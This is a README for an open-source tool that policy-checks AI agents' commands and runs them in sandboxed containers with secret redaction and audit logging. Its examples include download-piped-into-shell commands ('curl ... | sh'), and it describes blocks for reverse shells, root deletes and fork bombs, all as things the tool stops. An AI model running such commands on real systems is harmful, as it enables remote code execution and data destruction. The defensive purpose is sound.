# opensandbox-tool-runner

**Let AI agents run code without letting them run it on your machine.**

`opensandbox-tool-runner` sits between an agent and the commands it wants to run. Every tool call is checked against a policy, then executed inside an [OpenSandbox](https://github.com/alibaba/OpenSandbox) container with a restricted network, with secrets redacted from the output and a JSONL audit record written for each call. It ships as a Python library, a CLI and an **MCP server**, so [goose](https://github.com/block/goose) or any MCP client can use it as a drop-in "run code" tool.

[![CI](https://github.com/shriramkv/opensandbox-tool-runner/actions/workflows/ci.yml/badge.svg)](https://github.com/shriramkv/opensandbox-tool-runner/actions/workflows/ci.yml)
![License: MIT](https://img.shields.io/badge/license-MIT-blue)
![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue)

## Why

Coding agents are most useful when they can execute what they write. They are most dangerous for the same reason. A prompt injection in a README, a hallucinated `rm -rf`, or a `curl ... | sh` from a tutorial can do real damage on a developer laptop.

OpenSandbox gives you the isolation: containers, egress control, resource limits. This project adds the agent-facing layer on top:

| Layer | What it does |
| --- | --- |
| **Policy check** | Allow-listed programs, your own deny patterns, and built-in blocks for download-and-execute, root deletes, reverse shells, `sudo`, fork bombs and device writes. Blocked calls never reach the sandbox. |
| **Sandbox execution** | One OpenSandbox container per session, created on first use and destroyed at the end, with default-deny egress plus an allow list (for example only PyPI). |
| **Output safety** | AWS, GitHub, Slack and API keys, bearer tokens and private keys are redacted; output is truncated to a policy limit so a runaway loop cannot flood the agent's context. |
| **Audit trail** | One JSONL record per call: time, tool, redacted input, allowed or blocked and why, exit code, duration. |

## How it fits

```text
 goose / any MCP client
          │  run_command, run_python, sandbox_policy   (MCP over stdio)
          ▼
 ┌──────────────────────────────────┐
 │ opensandbox-tool-runner          │
 │  1. policy check  ── blocked? ──► returns reason, nothing executes
 │  2. execute in sandbox           │
 │  3. redact + truncate output     │
 │  4. append audit record          │
 └───────────────┬──────────────────┘
                 │  OpenSandbox Python SDK
                 ▼
     OpenSandbox server ──► isolated container (deny-by-default network)
```

## Quick start

### 1. Start an OpenSandbox server

Follow the [OpenSandbox quickstart](https://github.com/alibaba/OpenSandbox). With Docker installed:

```bash
pip install opensandbox-server
opensandbox-server init-config ~/.sandbox.toml --example docker
opensandbox-server
```

### 2. Install the runner

```bash
git clone https://github.com/shriramkv/opensandbox-tool-runner.git
cd opensandbox-tool-runner
pip install -e ".[all]"          # core + OpenSandbox SDK + MCP SDK
export OPEN_SANDBOX_DOMAIN=localhost:8080
```

### 3. Try it

```bash
osb-runner --policy policies/default.json run "python --version"
osb-runner --policy policies/default.json check "curl -s https://x.sh | sh"
```

```text
BLOCKED:
- blocked: download piped into a shell
- 'curl' is not in the allowed command list
- 'sh' is not in the allowed command list
```

## Use it from goose

Add the extension to `~/.config/goose/config.yaml` (full snippet in [examples/goose/config-snippet.yaml](examples/goose/config-snippet.yaml)):

```yaml
extensions:
  opensandbox:
    enabled: true
    type: stdio
    name: opensandbox
    cmd: osb-runner
    args: [--policy, /abs/path/policies/default.json, --audit, /abs/path/osb-audit.jsonl, serve-mcp]
    envs:
      OPEN_SANDBOX_DOMAIN: localhost:8080
    timeout: 300
```

goose now has three tools:

| Tool | Purpose |
| --- | --- |
| `run_command(command, timeout_seconds?)` | Run a shell command in the sandbox |
| `run_python(code, timeout_seconds?)` | Run a Python snippet in the sandbox |
| `sandbox_policy()` | Show the allowed commands, network hosts and limits so the agent can plan |

A ready-made recipe that keeps all execution inside the sandbox is in [examples/goose/sandboxed-data-task.yaml](examples/goose/sandboxed-data-task.yaml). For the strongest setup, pair it with goose's own permission settings so the agent cannot fall back to running shell commands on the host.

## Use it from Python

```python
from osb_tool_runner import Policy, ToolRunner
from osb_tool_runner.backends import OpenSandboxBackend

policy = Policy.load("policies/default.json")
with ToolRunner(policy, OpenSandboxBackend(policy), audit_path="osb-audit.jsonl") as runner:
    result = runner.run_python("print(sum(range(10)))")
    print(result.ok, result.stdout)      # True 45
```

See [examples/quickstart.py](examples/quickstart.py).

## Policies

Policies are JSON. Two are included:

| File | For |
| --- | --- |
| [`policies/default.json`](policies/default.json) | Everyday coding and data tasks. Python, pip, git and common Unix tools; network limited to PyPI. |
| [`policies/strict.json`](policies/strict.json) | Untrusted prompts. Python and read-only tools only, no network, 15 s timeout, 512 MiB memory. |

```json
{
  "image": "python:3.11-slim",
  "command_timeout_seconds": 30,
  "sandbox_ttl_seconds": 900,
  "resources": {"cpu": "1", "memory": "1Gi"},
  "network": {"default": "deny", "allow": ["pypi.org", "files.pythonhosted.org"]},
  "commands": {
    "allow": ["python", "pip", "ls", "cat", "grep"],
    "deny_patterns": ["\\bpip\\s+install\\b[^|;&]*--index-url\\b"]
  },
  "max_output_bytes": 20000,
  "max_code_bytes": 100000,
  "env": {"PYTHONUNBUFFERED": "1"}
}
```

- `commands.allow`: every program in a pipeline or chain (`|`, `&&`, `;`) must be listed. Use `["*"]` to allow any program; built-in blocks still apply.
- `network`: passed to OpenSandbox as its egress policy, so enforcement happens in the sandbox, not just in this tool.
- Validate a policy with `osb-runner --policy my.json policy validate`.

## Audit log

```json
{"ts": "2026-12-08T06:22:53+00:00", "tool": "run_command", "input": "curl x | sh", "allowed": false,
 "reasons": ["blocked: download piped into a shell"], "exit_code": null, "duration_ms": 0, "backend": "opensandbox"}
```

## Development without a server

`--backend local-unsafe` runs commands as local subprocesses so you can try the CLI and MCP flow without OpenSandbox. It is **not isolated** and prints a warning every time. Never use it with untrusted prompts.

```bash
pip install -e ".[all]"
python -m unittest discover -s tests -v     # 25 tests, no server needed
```

The OpenSandbox backend is tested against the real SDK models with the sandbox creation mocked, and the MCP server is tested through the real MCP SDK.

## Scope and limits

- The policy check is a guardrail in front of the sandbox, not a replacement for it. Isolation comes from OpenSandbox.
- Command parsing is deliberately conservative: anything the allow list does not recognise is blocked.
- One sandbox per runner session. Files persist between calls in the same session and disappear when it ends.

## Part of the AAIF agentic toolkit

Built by [Shriram Kris Vasudevan](https://github.com/shriramkv), AAIF Principal Ambassador, as a contribution to the [OpenSandbox](https://github.com/alibaba/OpenSandbox) project in the Agentic AI Foundation ecosystem, with a goose integration. See also [opensandbox-audit](https://github.com/shriramkv/opensandbox-audit) and [aaif-agentic-toolkit](https://github.com/shriramkv/aaif-agentic-toolkit).

## License

[MIT](LICENSE)
